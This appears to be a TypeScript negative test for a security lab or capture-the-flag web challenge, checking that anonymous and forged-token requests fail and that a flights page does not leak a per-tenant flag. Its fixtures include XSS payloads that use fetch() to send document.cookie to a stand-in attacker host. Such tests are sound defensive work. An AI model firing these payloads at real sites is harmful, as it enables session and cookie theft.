import { assert, type Ctx } from '../../cli/harness.ts';
const APP = 'https://app.northwind.example';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};

export default async function negative(ctx: Ctx) {
  const anon = ctx.anon();
  assert((await anon.get('/workbench')).status === 401, 'anonymous request must be rejected');
  assert((await anon.get('/enter')).status === 401, '/enter without token');
  assert(
    (await anon.get('/enter?token=' + ctx.forgeToken('wrong-secret', 'u_x'))).status === 401,
    'forged token',
  );

  const c = await ctx.enter('u_normal');
  const clean = (r: { text: string }, what: string) =>
    assert(
      !r.text.includes(ctx.flag('u_normal')),
      what + ' must not reveal the flag: ' + r.text.slice(0, 600),
    );
  clean(await c.get('/workbench'), 'workbench');
  for (const q of [
    "';fetch(`https://exploit.attacker.example/c?`+document.cookie)//",
    '</script><img src=x onerror=fetch(`https://exploit.attacker.example/c?`+document.cookie)>',
    '<img src=x onerror=alert(1)>',
  ])
    clean(await deliver(c, '', APP + '/flights?to=' + encodeURIComponent(q)), 'payload ' + q);
  assert(ctx.flag('u_normal') !== ctx.flag('u_other'), 'flags differ per tenant');
}
